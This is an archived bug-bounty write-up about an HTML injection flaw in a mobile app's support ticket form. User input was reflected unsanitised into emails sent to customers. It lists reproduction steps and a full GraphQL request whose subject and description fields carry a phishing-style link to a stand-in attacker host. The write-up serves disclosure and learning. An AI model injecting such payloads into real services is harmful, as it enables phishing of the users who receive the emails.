# HTML Injection in Mobile App Support Ticket Form on target.tech

- **Source URL:** https://medium.com/@shobitsharma/html-injection-in-mobile-app-support-ticket-form-on-target-tech-f45d2de510af?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240818232727/https://medium.com/@shobitsharma/html-injection-in-mobile-app-support-ticket-form-on-target-tech-f45d2de510af
- **Fetched:** 2026-12-25
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7017 (id 7017)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# HTML Injection in Mobile App Support Ticket Form on target.tech

**Overview**: I was invited to a private bug bounty program hosted on [YesWeHack](https://yeswehack.com/). After reviewing the program’s rules, during this testing phase, I identified a critical HTML injection vulnerability in the support ticket submission form of the mobile app on target.tech.

**Description:** An HTML injection vulnerability was discovered in the support ticket submission form of the mobile app. This issue occurs because user inputs are not properly sanitized before being included in support ticket emails sent to customers. As a result, malicious HTML content can be injected into these emails.

**Exploitation:**

**Proof of Concept (PoC):**

1. **Open the Mobile App:** Launch the mobile application and navigate to the support section.
2. **Go to Account:** Access the account management area.
3. **Raise an Issue:** Initiate a new support ticket by selecting the option to raise an issue.
4. **Enter Mandatory Details:** Fill in the required fields, including the “Subject” and “Description” fields with HTML injection payloads.
5. **Add Attachment:** Attach a file if necessary, though this is not required for the HTML injection to be successful.
6. **Submit:** Submit the support ticket.
7. **Open the Email:** Check the support ticket email received from target support.
8. **Verify HTML Injection:** Observe that the HTML content injected in the “Subject” and “Description” fields is reflected in the email content.

**Request**

```
Host: target.tech
Content-Type: application/json
X-Community-Id: a81afe82-bd66-4129-9439-71ea8229529c
X-Language: en_US
Accept: */*
Sec-Fetch-Dest: empty
Sec-Fetch-Site: same-origin
Accept-Language: en-IN,en-GB;q=0.9,en;q=0.8
Accept-Encoding: gzip, deflate, br
Sec-Fetch-Mode: cors
Origin: https://target.tech
Referer: https://target.tech/help/support/requests/new
Content-Length: 1356
X-Baselanguage: en_US
{
  "query": "\n      mutation UpdateProcessState($input: UpdateProcessStateInput!) {\n        updateProcessState(input: $input) {\n          process {\n            executionTokenId\n            activityId\n            screen {\n              title\n              allComponents\n              buttons\n              children\n            }\n            caseNumber\n          }\n        }\n      }\n    ",
  "variables": {
    "input": {
      "command": "RESUME",
      "processId": "642c29d3df738b59d3ad414f",
      "executionTokenId": "65708703f5150f7159053004",
      "activityId": "node-642c29d3df738b59d3ad4146",
      "processVariables": {
        "BUTTON_ACTION": "BUTTON_313",
        "newScreen_311": {
          "plainFieldValues": {
            "Email_ID": "shobit1-ywh-e7d2805adeccdab8@yeswehack.ninja",
            "Query_type": "Sign Up / Login Issues",
            "SUBJECT": "<a href=\"http://www.attacker11.com\">Click here for further enquiry</a>  <h1>User Subject</h1>",
            "Issue": "<p style=\"margin: 0;\"><a href=\"http://www.attacker11.com\">Click here for further enquiry</a>  <h1>User Subject</h1></p>",
            "target_Subcategory": "Unable to download target",
            "Mandatory_Attachment": [
              {
                "fileName": "www.YTS.MX.jpeg",
                "url": "https://target.sprinklr.com/community/a81afe82-bd66-4129-9439-71ea8229529c/www.YTS.MX-f36d1570-04d8-4cf1-983c-c558fe6e217b-777031070.jpeg",
                "contentType": "IMAGE"
              }
            ],
            "Attachement": [
              
            ]
          }
        }
      },
      "clientMutationId": "1"
    }
  }
}
```
**Response**

```
Date: Wed, 06 Dec 2023 14:40:19 GMT
Content-Type: application/json; charset=utf-8
Cache-Control: no-cache, private, no-store, must-revalidate
Content-Security-Policy: frame-ancestors 'self'
Etag: W/"eb-XWTFiSKLqFGVydi+yriahw"
Vary: Accept-Encoding
X-Content-Type-Options: nosniff
X-Envoy-Upstream-Service-Time: 2552
X-Frame-Options: sameorigin
X-Xss-Protection: 1
Cf-Cache-Status: DYNAMIC
Server: cloudflare
Cf-Ray: 8315487768463989-MAA
{
  "data": {
    "updateProcessState": {
      "process": {
        "executionTokenId": "65708703f5150f7159053004",
        "activityId": "node-642c29d3df738b59d3ad4148",
        "screen": {
          "title": null,
          "allComponents": null,
          "buttons": null,
          "children": null
        },
        "caseNumber": "4636884"
      }
    }
  }
}
```
**Risk:**

The HTML injection vulnerability poses several significant risks:

1. **Cross-Site Scripting (XSS) Attacks**
2. **Phishing Attacks**
3. **Malware Distribution**
4. **Reputation Damage**

**Outcome:** This vulnerability report was accepted by the YesWeHack private bug bounty program, and I was rewarded with a bounty for my findings. The issue was addressed, and the recommended remediation measures were implemented to enhance the security of the application.

**Let’s Learn Together:** I believe that collaboration and knowledge-sharing are key to improving software and web application security. If you’re interested in discussing this report, sharing insights, or learning more about security practices, feel free to connect with me. Let’s work together to make the digital world safer!

- [https://x.com/shobit1](https://x.com/shobit1)
- shobit1-ywh-e7d2805adeccdab8@yeswehack.ninja
